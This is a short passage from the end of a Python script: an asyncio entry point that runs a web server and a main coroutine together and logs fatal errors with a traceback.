    await asyncio.gather(_start_web(), _main())

if __name__ == "__main__":
    try:
        asyncio.run(_run_all())
    except (KeyboardInterrupt, SystemExit):
        pass
    except Exception as e:
        log.error(f"Fatal: {e}\n{traceback.format_exc()}")
